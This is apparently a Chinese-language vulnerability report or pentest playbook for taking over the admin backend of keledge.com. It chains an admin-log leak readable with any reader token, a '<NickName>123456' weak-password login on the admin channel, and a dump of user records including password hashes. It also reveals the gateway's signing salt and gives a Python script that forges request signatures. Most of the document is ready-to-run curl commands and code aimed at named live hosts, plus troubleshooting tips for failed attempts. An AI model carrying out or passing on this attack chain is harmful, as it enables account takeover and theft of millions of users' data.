# admin.keledge.com 后台管理员弱凭据接管（<NickName>123456）

## 0. 一句话链路

低权限/任意读者 token → `/v1/api/log/list` 泄露后台管理员登录名 → 用「昵称+123456」弱口令打 `POST /v1/api/userinfo/login`（`type=1` 管理员通道）→ 返回 `UserType=1` + AccessToken → 后台完全接管（全量用户表含密码哈希、角色/权限/合同）。

## 1. 前置条件

- 一个**任意普通读者登录态**（AccessToken）。可用同产品其它链获取，例如：
  - `/v1/api/sms/create`（type=3，任意手机号）→ `/v1/api/sms/list` 读明文验证码 → `/v1/api/userinfo/login`（type=3）登录；
  - 或复用任何已泄露的 reader AccessToken。
- 无需管理员权限即可读 `/v1/api/log/list`（实测普通 token 返回 200 管理员操作日志）。
- 目标登录接口：`https://apiphp.keledge.com/v1/api/userinfo/login`（`Content-Type: application/x-www-form-urlencoded`）。
- 现在该接口要求额外公共参数 `deviceToken` 与 `AppId`，缺哪个报哪个（见第 5 节）。

## 2. 步骤一：从低权限接口捞管理员登录名

```bash
curl -sk "https://apiphp.keledge.com/v1/api/log/list?ps=500&accessToken=<普通读者AccessToken>&deviceToken=11111111-1111-1111-1111-111111111111&AppId=1"
```

判据：HTTP 200 且

```json
{"Success":true,"Code":200,"Data":[{"UserName":"<管理员登录名>","RelatedUserId":<UserId>,"Message":"...","Level":"OPERATE"}]}
```

要拿的就是 `Data[].UserName` 与 `Data[].RelatedUserId`。

同一 reader token 调 `GET /v1/api/user/list` 应返回 `Code:35 您无权访问`，用它做权限差异对照，证明上一步是「低权限可读」。

## 3. 步骤二：弱口令登录（type=1 管理员通道）

口令规律：**`<NickName>123456`**（实测命中 `weihl123` / `weihl123456`）。

```bash
curl -sk -X POST "https://apiphp.keledge.com/v1/api/userinfo/login" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data "account=<管理员登录名>&password=<管理员登录名>123456&type=1&deviceToken=11111111-1111-1111-1111-111111111111&AppId=1"
```

成功判据（HTTP 200 +）：

```json
{"Success":true,"Code":200,"Description":"登录成功",
 "Data":{"Id":<UserId>,"NickName":"<账号>","UserType":1,
         "Secret":"<用户Secret>",
         "ExtendData":{"AccessToken":"<管理员AccessToken>","RefreshToken":"<...>",
                       "IsSuperAdmin":false,"OrganizationId":<orgId>}}}
```

关键判定字段是 `Data.UserType == 1`（管理员）且 `ExtendData.AccessToken` 非空。

必须做一次错误口令对照：

```bash
--data "account=<账号>&password=123456&type=1&deviceToken=...&AppId=1"
# → {"Success":false,"Code":31,"Description":"用户名或密码错误"}
```

## 4. 步骤三：坐实管理员权限

```bash
T=<管理员AccessToken>
D=11111111-1111-1111-1111-111111111111

# 全量用户表（含密码哈希）
curl -sk "https://apiphp.keledge.com/v1/api/user/list?ps=2&accessToken=$T&deviceToken=$D&AppId=1"
# → Data.RecordCount≈2222341，ItemList[].Password="E7D78BA3F326E51B2322E2E1B4544D6B3C4C4779"

# 角色 / 权限 / 合同
curl -sk "https://apiphp.keledge.com/v1/api/role/list?accessToken=$T&deviceToken=$D&AppId=1"          # RecordCount=10
curl -sk "https://apiphp.keledge.com/v1/api/permission/list?accessToken=$T&deviceToken=$D&AppId=1"    # RecordCount=261
curl -sk "https://apiphp.keledge.com/v1/api/contract/list?ps=1&accessToken=$T&deviceToken=$D&AppId=1" # RecordCount=994

# 管理员操作日志（带审计字段）
curl -sk "https://apiphp.keledge.com/v1/api/log/list?ps=3&accessToken=$T&deviceToken=$D&AppId=1"
```

## 5. 浏览器等价通路（admin 前端网关）

`admin.keledge.com` 前端实际走 `https://gateway.keledge.com/transfer`，公共参数与签名来自：

- `https://admin.keledge.com/config.js`：
  ```js
  var baseUrl = 'https://gateway.keledge.com/transfer'
  var transferUrl = "kezhi_admin";
  var tokenShaVer = { AppId:'6', apiversion:'1.0', appversion:'1.3.3' };
  ```
- `https://admin.keledge.com/static/js/app.bundle.80011b27.js` 中 `setToken`：
  每个参数转成 `"<小写key>/<原key>=<value>"` → 整体字典序 sort → 逐个取 `/` 之后部分 → 直接拼接 → 末尾加盐 `23LKIUHyjn&*(tfs` → SHA1。

请求公共参数（POST form）：
`random, BridgePlatformName=kezhi_admin, ApiName, accessToken(可空), deviceToken, AppId=6, apiversion=1.0, appversion=1.3.3, nonce(uuid), timestamp("yyyy-MM-dd HH:mm:ss")` + 业务参数，最后追加 `Token=<sha1>`。

Python 示例：

```python
import hashlib, time, uuid, urllib.parse, urllib.request, ssl
SALT = '23LKIUHyjn&*(tfs'
def forge(p):
    items = [f"{k.lower()}/{k}={'' if v is None else v}" for k, v in p.items()]
    items.sort()
    return hashlib.sha1((''.join(x[x.index('/')+1:] for x in items) + SALT).encode()).hexdigest()

p = {'random': str(time.time()), 'BridgePlatformName': 'kezhi_admin', 'ApiName': '',
     'accessToken': '', 'deviceToken': '11111111-1111-1111-1111-111111111111',
     'AppId': '6', 'apiversion': '1.0', 'appversion': '1.3.3',
     'nonce': str(uuid.uuid4()), 'timestamp': time.strftime('%Y-%m-%d %H:%M:%S'),
     'account': '<账号>', 'password': '<账号>123456', 'type': '1'}
p['Token'] = forge(p)
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
req = urllib.request.Request('https://gateway.keledge.com/transfer/v1/api/userinfo/login',
        data=urllib.parse.urlencode(p).encode(),
        headers={'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': 'Mozilla/5.0'})
print(urllib.request.urlopen(req, timeout=25, context=ctx).read().decode())
```

判据：`Code:200 登录成功`，`Data.UserType=1`，`ExtendData.AccessToken` 可用。`ApiName` 传空串或 `/v1/api/userinfo/login` 实测均可通过。

## 6. 失败时的常见原因

| 回显 | 原因 / 处理 |
|---|---|
| `Code:14 缺少参数:DeviceToken` | 补 `deviceToken=11111111-1111-1111-1111-111111111111` |
| `Code:14 缺少参数:AppId` | 补 `AppId`；实测 1/6/7/12/63 均可通过（不同 AppId 不影响账号体系） |
| `Code:31 用户名或密码错误` | 账号名或口令不对；注意登录名来自 `log/list` 的 `UserName` 字段，不是 Id |
| `Code:34 请登录`（log/list） | 未带有效 `accessToken`；先取任意读者登录态 |
| `Code:35 您无权访问`（user/list） | 当前是普通读者 token 而非管理员 token；说明弱口令那步没成功 |
| 网关 `Code:11 api接口签名错误` | 签名参数集合不对：漏 `random/ApiName/apiversion/appversion/nonce/timestamp`，或排序/取 `/` 后的逻辑写错，或盐写错 |
| 网关 `Code:34 设备绑定失败` | `deviceToken` 为空，填一个 UUID 形式设备号 |

## 7. 判重与关联

- 与「DCD 出版社管理员默认弱凭据（`<昵称>123456`，dcdgateway/dcd/net/user/login）」同一口令生成规律，但**资产与账号体系不同**：本条打的是 `admin.keledge.com` 管理后台（apiphp `/v1/api/userinfo/login type=1`），那条打的是 DCD 发行平台。
- 与「gateway userinfo/login type 白名单绕过跨应用登录后台」区别：那条靠 `mgapi` 泄露的供应商明文凭据 + `type` 绕过；本条靠**后台操作日志泄露管理员登录名 + 弱口令**，不依赖任何泄露口令。